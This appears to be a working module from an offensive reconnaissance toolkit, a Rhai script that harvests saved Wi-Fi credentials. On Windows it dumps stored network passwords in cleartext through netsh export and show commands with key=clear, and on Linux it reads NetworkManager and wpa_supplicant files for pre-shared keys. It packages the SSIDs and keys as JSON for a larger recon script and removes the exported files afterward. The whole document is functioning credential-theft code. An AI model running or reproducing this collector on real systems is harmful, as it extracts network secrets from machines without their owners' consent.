// recon_wifi.rhai - Wi-Fi saved-profile collector (vectra ModWifi equivalent).
//
// Windows: `netsh wlan export profiles key=clear` into a scratch dir via the
// exec natives, parses the exported XML (SSID / authentication / keyMaterial),
// then deletes the scratch dir. Falls back to `netsh wlan show profile
// name=... key=clear` parsing for anything the export missed.
// Linux: NetworkManager system-connections files and wpa_supplicant configs.
//
// Output: single JSON object, {"wifi": {...}} - consumed by recon_full.rhai
// and asserted by the mock-harness tests.
//
// NOTE (rhai/sync): script `fn`s cannot mutate outer scope, so JSON assembly
// helpers are pure and all accumulation happens inline.

fn json_escape(s) {
    let out = "";
    for c in s {
        if c == '\\' { out += "\\\\"; }
        else if c == '"' { out += "\\\""; }
        else if c == '\n' { out += "\\n"; }
        else if c == '\r' { out += "\\r"; }
        else if c == '\t' { out += "\\t"; }
        else { out += c; }
    }
    out
}

// One {"ssid",...} object fragment.
fn profile_json(ssid, auth, key, source) {
    "{\"ssid\":\"" + json_escape(ssid) + "\""
        + ",\"auth\":\"" + json_escape(auth) + "\""
        + ",\"key\":\"" + json_escape(key) + "\""
        + ",\"source\":\"" + json_escape(source) + "\"}"
}

// Extract the text between <tag> and </tag>; "" when absent.
fn xml_tag(xml, tag) {
    let parts = xml.split("<" + tag + ">");
    if parts.len() < 2 { return ""; }
    let rest = parts[1];
    let endp = rest.split("</" + tag + ">");
    if endp.len() < 1 { return ""; }
    let o = endp[0];
    o.trim();
    return o;
}

// Value after the first ":" in a "label: value" netsh line.
fn after_colon(line) {
    let parts = line.split(":");
    if parts.len() < 2 { return ""; }
    let out = parts[1];
    let i = 2;
    while i < parts.len() { out += ":" + parts[i]; i += 1; }
    out.trim();
    return out;
}

let is_win = internal_env("OS") == "Windows_NT";
let sep = if is_win { "\\" } else { "/" };
let profiles = "";   // JSON array fragments
let count = 0;
let errors = "";
let seen = "\n";     // newline-joined SSIDs already collected

if is_win {
    // ── Pass 1: netsh export (key=clear) into a scratch dir ─────────────
    let scratch = internal_env("TEMP") + sep + "wlanx_" + internal_crc32(internal_hostname());
    internal_mkdir(scratch);
    let exp = exec_os("netsh wlan export profiles key=clear folder=\"" + scratch + "\"");
    let listing = internal_ls(scratch);
    if internal_json_get(listing, "error") == "null" {
        let i = 0;
        loop {
            let name = internal_json_get(listing, i.to_string() + ".name");
            if name == "null" { break; }
            i += 1;
            if !name.to_lower().ends_with(".xml") { continue; }
            let xml = internal_read(scratch + sep + name);
            if xml.len() == 0 || xml.starts_with("Error") { continue; }
            let ssid = xml_tag(xml, "name");
            let auth = xml_tag(xml, "authentication");
            let key  = xml_tag(xml, "keyMaterial");
            if ssid.len() > 0 && !seen.contains("\n" + ssid + "\n") {
                seen += ssid + "\n";
                if profiles.len() > 0 { profiles += ","; }
                profiles += profile_json(ssid, auth, key, "netsh-export");
                count += 1;
            }
        }
    } else {
        if errors.len() > 0 { errors += ","; }
        errors += "\"export listing failed\"";
    }
    // Scratch cleanup - never leave exported keys on disk.
    internal_delete(scratch);

    // ── Pass 2: show-profiles fallback for anything export missed ───────
    let list_out = exec_os("netsh wlan show profiles");
    for line in list_out.split("\n") {
        if line.contains("All User Profile") || line.contains("Current User Profile") {
            let ssid = after_colon(line);
            if ssid.len() == 0 || seen.contains("\n" + ssid + "\n") { continue; }
            seen += ssid + "\n";
            let detail = exec_os("netsh wlan show profile name=\"" + ssid + "\" key=clear");
            let auth = "";
            let key = "";
            for dl in detail.split("\n") {
                if dl.contains("Authentication") { auth = after_colon(dl); }
                if dl.contains("Key Content") { key = after_colon(dl); }
            }
            if profiles.len() > 0 { profiles += ","; }
            profiles += profile_json(ssid, auth, key, "netsh-show");
            count += 1;
        }
    }
} else {
    // ── NetworkManager system-connections (needs read perm on /etc) ─────
    let nm_dir = "/etc/NetworkManager/system-connections";
    let listing = internal_ls(nm_dir);
    if internal_json_get(listing, "error") == "null" {
        let i = 0;
        loop {
            let name = internal_json_get(listing, i.to_string() + ".name");
            if name == "null" { break; }
            let is_dir = internal_json_get(listing, i.to_string() + ".is_dir") == "true";
            i += 1;
            if is_dir { continue; }
            let body = internal_read(nm_dir + "/" + name);
            if body.len() == 0 || body.starts_with("Error") { continue; }
            let ssid = "";
            let key = "";
            for line in body.split("\n") {
                let t = line;
                t.trim();
                if t.starts_with("ssid=") { ssid = t.sub_string(5, t.len() - 5); }
                if t.starts_with("psk=")  { key  = t.sub_string(4, t.len() - 4); }
            }
            if ssid.len() > 0 && !seen.contains("\n" + ssid + "\n") {
                seen += ssid + "\n";
                if profiles.len() > 0 { profiles += ","; }
                profiles += profile_json(ssid, "wpa-psk", key, "networkmanager");
                count += 1;
            }
        }
    } else {
        if errors.len() > 0 { errors += ","; }
        errors += "\"cannot read " + nm_dir + "\"";
    }

    // ── wpa_supplicant configs ──────────────────────────────────────────
    let wpa_files = ["/etc/wpa_supplicant/wpa_supplicant.conf", "/etc/wpa_supplicant.conf"];
    for wf in wpa_files {
        if internal_exists(wf) != "true" { continue; }
        let body = internal_read(wf);
        if body.len() == 0 || body.starts_with("Error") { continue; }
        let ssid = "";
        let key = "";
        for line in body.split("\n") {
            let t = line;
                t.trim();
            if t.starts_with("ssid=") {
                if ssid.len() > 0 && !seen.contains("\n" + ssid + "\n") {
                    seen += ssid + "\n";
                    if profiles.len() > 0 { profiles += ","; }
                    profiles += profile_json(ssid, "wpa-psk", key, "wpa_supplicant");
                    count += 1;
                }
                ssid = t.sub_string(5, t.len() - 5);
                key = "";
            }
            if t.starts_with("psk=") { key = t.sub_string(4, t.len() - 4); }
        }
        if ssid.len() > 0 && !seen.contains("\n" + ssid + "\n") {
            seen += ssid + "\n";
            if profiles.len() > 0 { profiles += ","; }
            profiles += profile_json(ssid, "wpa-psk", key, "wpa_supplicant");
            count += 1;
        }
    }
}

return "{\"wifi\":{\"count\":" + count
    + ",\"profiles\":[" + profiles + "]"
    + ",\"errors\":[" + errors + "]}}";
